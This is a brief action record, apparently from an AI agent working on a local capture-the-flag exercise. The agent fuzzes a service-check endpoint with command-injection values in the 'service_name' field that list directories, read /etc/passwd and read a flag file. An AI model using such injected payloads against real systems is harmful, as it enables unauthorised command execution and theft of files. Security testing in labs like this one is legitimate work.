# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"service_name\":\"{{params(p)}}\"}","concurrent":1,"content-type":"application/json","fuzztag":true,"max-requests":6,"method":"POST","timeout":30,"url":"http://127.0.0.1:32976/check_service","variables":{"p":["-t custom ls","-t custom ls /app","-t custom cat /etc/passwd","-t custom \\\"cat FLAG.txt\\\"","-t custom \\\"cat /app/FLAG.txt\\\"","-t custom \\\"ls -la /\\\""]}},"identifier":"read_flag_attempts"}
```

